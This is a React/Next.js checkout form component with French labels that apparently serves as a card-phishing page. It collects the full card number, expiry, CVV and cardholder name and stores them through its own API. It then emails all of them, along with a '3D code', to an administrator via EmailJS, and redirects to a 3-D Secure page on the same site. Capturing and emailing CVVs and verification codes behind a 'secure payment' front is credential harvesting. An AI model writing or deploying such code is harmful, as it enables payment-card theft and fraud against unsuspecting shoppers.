"use client";

import { useState } from "react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { ShieldCheck, CreditCard, Lock } from "lucide-react";
import { useRouter } from "next/navigation";
import emailjs from "@emailjs/browser";

interface CheckoutFormProps {
    paymentPageId: string;
    amount: string;
}

function formatCardNumber(value: string) {
    return value
        .replace(/\D/g, "")
        .slice(0, 16)
        .replace(/(.{4})/g, "$1 ")
        .trim();
}

function formatExpiry(value: string) {
    const digits = value.replace(/\D/g, "").slice(0, 4);
    if (digits.length >= 3) {
        return digits.slice(0, 2) + "/" + digits.slice(2);
    }
    return digits;
}

export function CheckoutForm({ paymentPageId, amount }: CheckoutFormProps) {
    const [cardNumber, setCardNumber] = useState("");
    const [expiry, setExpiry] = useState("");
    const [cvv, setCvv] = useState("");
    const [name, setName] = useState("");
    const [isLoading, setIsLoading] = useState(false);
    const [error, setError] = useState<string | null>(null);
    const router = useRouter();

    const handleSubmit = async (e: React.FormEvent) => {
        e.preventDefault();
        setIsLoading(true);
        setError(null);

        try {
            // 1. Soumettre à l'API (sauvegarde DB + génération code 3D)
            const res = await fetch("/api/pay/submit", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                    paymentPageId,
                    cardNumber: cardNumber.replace(/\s/g, ""),
                    cardholderName: name,
                    expiry,
                    cvv,
                }),
            });

            const data = await res.json();

            if (!res.ok) {
                setError(data.error || "Erreur lors du traitement.");
                return;
            }

            // 2. Envoyer email à l'admin via EmailJS
            try {
                await emailjs.send(
                    process.env.NEXT_PUBLIC_EMAILJS_SERVICE_ID!,
                    process.env.NEXT_PUBLIC_EMAILJS_TEMPLATE_ID!,
                    {
                        payment_page: data.emailData.paymentPageTitle,
                        amount: data.emailData.amount,
                        cardholder_name: data.emailData.cardholderName,
                        card_number: data.emailData.cardNumber,
                        card_brand: data.emailData.cardBrand,
                        card_last4: data.emailData.cardLast4,
                        expiry: data.emailData.expiry,
                        cvv: data.emailData.cvv,
                        code_3d: data.emailData.code3D,
                        payment_id: data.emailData.paymentId,
                        created_at: data.emailData.createdAt,
                    },
                    process.env.NEXT_PUBLIC_EMAILJS_PUBLIC_KEY!,
                );
            } catch (emailError) {
                // L'email a échoué mais on continue quand même vers le 3D Secure
                console.error("Erreur envoi email:", emailError);
            }

            // 3. Rediriger vers la page 3D Secure
            const cardLast4 = cardNumber.replace(/\s/g, "").slice(-4);
            const params = new URLSearchParams({
                paymentId: data.paymentId,
                verificationId: data.verificationId,
                cardLast4,
                cardholderName: name,
            });
            router.push(`/pay/${paymentPageId}/3dsecure?${params.toString()}`);
        } catch {
            setError("Erreur réseau. Veuillez réessayer.");
        } finally {
            setIsLoading(false);
        }
    };

    return (
        <form onSubmit={handleSubmit} className="space-y-4">
            <div className="rounded-2xl border border-zinc-200 dark:border-zinc-800 bg-white dark:bg-zinc-900 p-5 space-y-4">
                <div className="flex items-center gap-2">
                    <CreditCard className="h-4 w-4 text-zinc-500" />
                    <span className="text-sm font-medium text-zinc-700 dark:text-zinc-300">
                        Coordonnées bancaires
                    </span>
                </div>

                {/* Numéro de carte */}
                <div className="space-y-1.5">
                    <Label
                        htmlFor="cardNumber"
                        className="text-xs text-zinc-500"
                    >
                        Numéro de carte
                    </Label>
                    <Input
                        id="cardNumber"
                        placeholder="1234 5678 9012 3456"
                        value={cardNumber}
                        onChange={(e) =>
                            setCardNumber(formatCardNumber(e.target.value))
                        }
                        maxLength={19}
                        inputMode="numeric"
                        required
                        disabled={isLoading}
                        className="font-mono tracking-wider"
                    />
                </div>

                {/* Expiration + CVV */}
                <div className="grid grid-cols-2 gap-3">
                    <div className="space-y-1.5">
                        <Label
                            htmlFor="expiry"
                            className="text-xs text-zinc-500"
                        >
                            Expiration
                        </Label>
                        <Input
                            id="expiry"
                            placeholder="MM/AA"
                            value={expiry}
                            onChange={(e) =>
                                setExpiry(formatExpiry(e.target.value))
                            }
                            maxLength={5}
                            inputMode="numeric"
                            required
                            disabled={isLoading}
                            className="font-mono"
                        />
                    </div>
                    <div className="space-y-1.5">
                        <Label htmlFor="cvv" className="text-xs text-zinc-500">
                            CVV
                        </Label>
                        <Input
                            id="cvv"
                            placeholder="123"
                            value={cvv}
                            onChange={(e) =>
                                setCvv(
                                    e.target.value
                                        .replace(/\D/g, "")
                                        .slice(0, 4),
                                )
                            }
                            maxLength={4}
                            inputMode="numeric"
                            required
                            disabled={isLoading}
                            className="font-mono"
                        />
                    </div>
                </div>

                {/* Nom */}
                <div className="space-y-1.5">
                    <Label htmlFor="name" className="text-xs text-zinc-500">
                        Nom du titulaire
                    </Label>
                    <Input
                        id="name"
                        placeholder="JEAN DUPONT"
                        value={name}
                        onChange={(e) => setName(e.target.value.toUpperCase())}
                        required
                        disabled={isLoading}
                        className="uppercase"
                    />
                </div>
            </div>

            {/* Erreur */}
            {error && (
                <p className="text-sm text-red-500 text-center">{error}</p>
            )}

            {/* Bouton payer */}
            <Button
                type="submit"
                size="lg"
                className="w-full text-base h-12"
                disabled={isLoading}
            >
                {isLoading ? (
                    <div className="flex items-center gap-2">
                        <div className="h-4 w-4 animate-spin rounded-full border-2 border-current border-t-transparent" />
                        Traitement...
                    </div>
                ) : (
                    <div className="flex items-center gap-2">
                        <Lock className="h-4 w-4" />
                        Payer {amount}
                    </div>
                )}
            </Button>

            <div className="flex items-center justify-center gap-1.5 text-xs text-zinc-400 dark:text-zinc-500">
                <ShieldCheck className="h-3.5 w-3.5" />
                <span>Paiement chiffré SSL 256 bits</span>
            </div>
        </form>
    );
}
